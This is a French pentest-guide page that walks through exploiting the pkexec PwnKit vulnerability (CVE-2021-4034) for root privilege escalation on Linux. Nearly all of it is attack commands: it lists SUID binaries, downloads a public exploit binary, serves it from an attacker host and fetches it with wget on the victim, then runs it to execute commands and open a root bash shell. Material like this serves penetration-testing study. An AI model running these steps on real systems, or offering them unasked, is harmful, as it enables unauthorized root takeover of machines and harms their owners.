---
icon: id-card
---

# SUID (Pkexec) - Élévation de privilèges Linux

{% hint style="info" %}
La vulnérabilité **CVE-2021-4034** (PwnKit) dans **pkexec** de **polkit** permet une escalade locale des privilèges sous Linux. En exploitant une mauvaise validation des arguments, un attaquant peut exécuter du code avec des droits root. Cette faille critique, facilement exploitable, affecte de nombreuses distributions et nécessite une mise à jour urgente de polkit.
{% endhint %}

{% embed url="https://github.com/ly4k/PwnKit" %}

### Étapes pour exploiter le binaire SUID `pkexec`

**Identifier les fichiers avec le bit SUID activé**

Pour rechercher les fichiers dotés du bit SUID (permettant une exécution avec les privilèges du propriétaire, souvent `root`), utilisez la commande :

```bash
find / -perm -4000 2>/dev/null
```

Parmi les résultats, repérez le binaire vulnérable **`pkexec`**.

<figure><img src="../../.gitbook/assets/image (2707).png" alt=""><figcaption></figcaption></figure>

### Exploitation de la vulnérabilité

**Télécharger l'exploit sur la machine attaquante**

Depuis votre machine attaquante, téléchargez le script d'exploitation :

```bash
curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o PwnKit
```

**Transférer l'exploit sur la machine victime**

Pour transférer l'exploit, lancez un serveur HTTP simple sur la machine attaquante :

```bash
python3 -m http.server 80
```

Sur la machine victime, téléchargez le fichier et attribuez-lui les droits d'exécution :

```bash
wget http://10.10.10.10/PwnKit
```

```bash
chmod +x PwnKit
```

<figure><img src="../../.gitbook/assets/image (2708).png" alt=""><figcaption></figcaption></figure>

#### Exécuter l'exploit

Une fois le fichier prêt, vous pouvez exécuter des commandes avec des privilèges root. Par exemple :

* Pour afficher l'identité de l'utilisateur (`id`) :

```bash
./PwnKit '<command>'
```

```bash
./PwnKit 'id'
```

<figure><img src="../../.gitbook/assets/image (2709).png" alt=""><figcaption></figcaption></figure>

* Pour obtenir une session bash avec les privilèges root :

```bash
./PwnKit 'bash -p'
```

<figure><img src="../../.gitbook/assets/image (2710).png" alt=""><figcaption></figcaption></figure>
